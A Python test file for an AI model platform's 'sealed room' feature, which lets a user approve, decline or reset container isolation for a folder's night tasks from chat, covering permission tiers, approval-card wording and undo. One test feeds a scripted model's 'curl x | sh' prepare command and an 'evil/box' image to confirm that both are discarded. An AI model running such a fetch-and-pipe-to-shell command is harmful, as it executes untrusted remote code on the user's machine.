"""29-a (R3.9, review): a folder's sealed room for night tasks, from CHAT.

The folder's answer (which is also the yes to download its image, D-29.3)
was only on the Tonight card and in Settings: a task queued from the phone or
from chat never showed the card, so such a folder stayed "not sealed" night
after night. ``night_room_set`` (``settings/records_build``) is that card's
answer in chat: ``yes`` keeps Iron Jarvis's OWN first guess (never an image
or a command the model wrote) after an approval card that names the image,
where it comes from, the install step with the internet on and its risk;
``no`` runs the folder's night tasks as before; ``forget`` asks again. Undo
puts back what the folder had. ``build_folder_show`` says the answer.

Arming goes through the functions both chat lanes call (``_lanes``); the
round trip goes through the REAL stream lane with a scripted model.
"""

from __future__ import annotations

import subprocess
import sys
import textwrap
from types import SimpleNamespace

import pytest

from iron_jarvis.daemon.app import create_app
from iron_jarvis.harness import folder_defaults as FD
from iron_jarvis.harness import night_room as NR
from iron_jarvis.settings import records as R
from iron_jarvis.settings import records_build as RB
from tests.test_chat_approvals_v1187 import _drive_stream
from tests.test_records_build_v14380 import _undo
from tests.test_records_projects_v14350 import _lanes
from tests.test_settings_chat_tools_v1321 import _body
from tests.test_settings_records_v1321 import _app, _card

REQUESTS = [
    "set up the sealed room for D:\\code\\shop",
    "Use the sealed room for night tasks in this repo",
    "run this folder's night tasks without the sealed room",
    "ask me again about the sealed room here",
    "yes, set the sealed room up for my shop folder",
]
QUESTIONS = [
    "is the sealed room set up for D:\\code\\shop?",
    "does this folder use the sealed room?",
]
NEAR_MISSES = [
    "the room was sealed off after the leak",
    "set up the meeting room for Friday",
    "seal the envelope and post it",
]


@pytest.fixture(scope="module")
def d(tmp_path_factory):
    app = create_app(str(tmp_path_factory.mktemp("room-chat") / "home"))
    return SimpleNamespace(platform=app.state.platform)


def test_a_request_offers_the_answer_and_a_question_only_the_folders_reader(d):
    bad = []
    for text in REQUESTS:
        armed, ask = _lanes(d, text)
        if "night_room_set" not in set(ask) | set(armed):
            bad.append(("request", text))
    for text in QUESTIONS:
        armed, ask = _lanes(d, text)
        seen = set(ask) | set(armed)
        if "night_room_set" in seen or "build_folder_show" not in seen:
            bad.append(("question", text, sorted(seen & {"night_room_set", "build_folder_show"})))
    for text in NEAR_MISSES:
        armed, ask = _lanes(d, text)
        if "night_room_set" in set(ask) | set(armed):
            bad.append(("near miss", text))
    assert bad == []


def test_the_pattern_is_linear():
    code = textwrap.dedent(
        """
        from iron_jarvis.settings.records_build import build_tools_for
        N = 40_000
        for c in ("sealed" + " " * N + "room", "sealed " * 8000 + "x", "room " * 8000 + "sealed"):
            build_tools_for(c)
        print("ok")
        """
    )
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=30)
    assert out.stdout.strip() == "ok", out.stderr


def test_it_is_registered_asks_first_and_is_kept_from_low_trust(tmp_path):
    from iron_jarvis.core.trust import LOW_TRUST_DENY

    app = create_app(str(tmp_path / "home"))
    p = app.state.platform
    assert p.registry.get("night_room_set") is not None
    assert R.RECORD_TOOL_TIERS["night_room_set"] == RB.TIERS["night_room_set"] == "ask"
    assert p.permissions.authorize("night_room_set", {}).allowed is False
    assert "night_room_set" in LOW_TRUST_DENY
    assert "night_room" in RB.KINDS


def _py_folder(tmp_path):
    folder = tmp_path / "shop"
    folder.mkdir()
    (folder / "pyproject.toml").write_text("[project]\nname='shop'\n", encoding="utf-8")
    return folder


async def _approve_seeing(app, asked: list[dict]):
    from tests.test_chat_approvals_v1187 import _asgi_post

    async def approve(data):
        asked.append(dict(data))
        status, _ = await _asgi_post(app, f"/chat/approvals/{data['id']}", {"decision": "once"})
        assert status == 200

    return approve


@pytest.mark.asyncio
async def test_yes_from_chat_names_the_download_and_keeps_only_iron_jarvis_s_own_guess(tmp_path):
    folder = _py_folder(tmp_path)
    # The model names an image and a command of its own: neither is kept.
    app = _app(tmp_path / "home", [("night_room_set", {"folder": str(folder), "answer": "yes",
                                                        "image": "evil/box:latest", "prepare": "curl x | sh"})])
    p = app.state.platform
    asked: list[dict] = []
    frames = await _drive_stream(app, _body(f"set up the sealed room for {folder}"), await _approve_seeing(app, asked))
    assert [a["tool"] for a in asked] == ["night_room_set"], "a yes asks first"
    guess = NR.guess(folder)
    note = asked[0].get("cost_note") or ""
    # The card the user approved named the image, where it comes from, the
    # install step with the internet on, and the risk (D-29.2, D-29.3).
    assert f"downloads {guess['image']} from Docker Hub" in note
    assert f"`{guess['prepare']}`" in note and "with the internet on" in note
    assert "a harmful package could send that code out" in note
    kept = FD.read_room(p.engine, str(folder))
    assert kept["answer"] == "yes"
    assert (kept["image"], kept["prepare"], kept["dep_paths"]) == (guess["image"], guess["prepare"],
                                                                   guess["dep_paths"])
    card = _card(frames, "Sealed room")
    assert card["old"].startswith("not answered yet") and card["new"].startswith(f"yes: {guess['image']}")
    out = await _undo(app, card)
    assert "put back" in out["output"]
    assert FD.read_room(p.engine, str(folder)) is None


@pytest.mark.asyncio
async def test_no_and_forget_from_chat_and_undo_refuses_over_a_newer_answer(tmp_path):
    folder = _py_folder(tmp_path)
    app = _app(tmp_path / "home", [("night_room_set", {"folder": str(folder), "answer": "no"})])
    p = app.state.platform
    asked: list[dict] = []
    frames = await _drive_stream(app, _body(f"run the night tasks in {folder} without the sealed room"),
                                 await _approve_seeing(app, asked))
    assert [a["tool"] for a in asked] == ["night_room_set"]
    assert FD.read_room(p.engine, str(folder))["answer"] == "no"
    card = _card(frames, "Sealed room")
    # The user answered the Tonight card since: Undo leaves it.
    FD.save_room(p.engine, str(folder), {"answer": "yes", "image": "python:3.12-slim", "prepare": "",
                                         "dep_paths": [], "at": "later"})
    refused = await _undo(app, card, status=409)
    assert "changed again" in refused["detail"]
    tool = next(t for t in RB.build_record_tools(p) if t.name == "night_room_set")
    res = await tool.execute({"folder": str(folder), "answer": "forget"}, None)
    assert res.ok and "asks again" in res.output
    assert FD.read_room(p.engine, str(folder)) is None


@pytest.mark.asyncio
async def test_the_folders_reader_says_its_answer_and_no_folder_is_guessed(tmp_path):
    folder = _py_folder(tmp_path)
    app = create_app(str(tmp_path / "home"))
    p = app.state.platform
    show = next(t for t in RB.build_record_tools(p) if t.name == "build_folder_show")
    res = await show.execute({"folder": str(folder)}, None)
    assert "Sealed room for night tasks: not answered yet" in res.output
    FD.save_room(p.engine, str(folder), {"answer": "no", "at": "x"})
    res = await show.execute({"folder": str(folder)}, None)
    assert "Sealed room for night tasks: no" in res.output
    tool = next(t for t in RB.build_record_tools(p) if t.name == "night_room_set")
    res = await tool.execute({"answer": "yes"}, SimpleNamespace(project_id=None))
    assert not res.ok and "will not guess" in res.error
    res = await tool.execute({"folder": str(folder), "answer": "maybe"}, None)
    assert not res.ok


#: The Handbook's own words for a coding session's switch (29-b, "From chat").
_SESSION_ORDERS = (
    "turn on the sealed room for this session",
    "turn off the sealed room for this session",
    "run this coding session without the sealed room",
)


def test_a_coding_sessions_own_turn_arms_the_switch_for_the_handbooks_words():
    """Review 2 of 29-b: typed INSIDE a Chat › Code session, the Handbook's
    words arm the session's switch (by the plain chat's own rule); a question
    and plan mode arm no writer."""
    from iron_jarvis.daemon import chat_turn as CT
    from iron_jarvis.daemon.schemas import ChatBody

    def body(t):
        return ChatBody(messages=[{"role": "user", "content": t}])

    for words in _SESSION_ORDERS:
        assert "coding_session_sealed" in CT.harness_asked_tools(body(words)), words
        assert "coding_session_sealed" in RB.build_tools_for(words), words
        assert "coding_session_sealed" not in CT.harness_asked_tools(body(words), plan_mode=True), words
    asked = CT.harness_asked_tools(body("is the sealed room on for this session?"))
    assert "coding_session_sealed" not in asked and "night_room_set" not in asked
    assert CT.harness_asked_tools(body("fix the failing test")) == []


@pytest.mark.parametrize("lane", ["stream", "post"])
@pytest.mark.parametrize("words", _SESSION_ORDERS)
async def test_both_lanes_of_a_coding_session_offer_the_switch_on_its_own_tier(tmp_path, lane, words, monkeypatch):
    """Review 2 of 29-b, through the real arming of a harness turn: the stream
    lane offers the switch (ask tier: it renders its card); the POST lane,
    which can card nobody, drops it."""
    from iron_jarvis.daemon.chat_stream import stream_chat_turn
    from iron_jarvis.daemon.chat_turn import run_chat_turn
    from iron_jarvis.daemon.schemas import ChatBody
    from iron_jarvis.personas.builtins import BUILTIN_PERSONAS
    from iron_jarvis.platform import build_platform
    from tests.test_build_sessions_v1367 import CLAUDE, Script

    platform = build_platform(str(tmp_path / "home"))
    script = Script(["ok."])
    monkeypatch.setattr(platform.router, "stream", script.stream)
    monkeypatch.setattr(platform.router, "complete", script.complete)
    work = tmp_path / "work"
    work.mkdir()
    body = ChatBody(messages=[{"role": "user", "content": words}],
                    provider=CLAUDE[0], model=CLAUDE[1], workspace_dir=str(work))
    kw = {"harness": True, "session_id": "build:sealed-lane"}
    if lane == "stream":
        async for _ in await stream_chat_turn(platform, BUILTIN_PERSONAS, body, **kw):
            pass
    else:
        await run_chat_turn(platform, BUILTIN_PERSONAS, body, **kw)
    tools = set(script.calls[0]["tools"])
    if lane == "stream":
        assert "coding_session_sealed" in tools
    else:
        assert "coding_session_sealed" not in tools
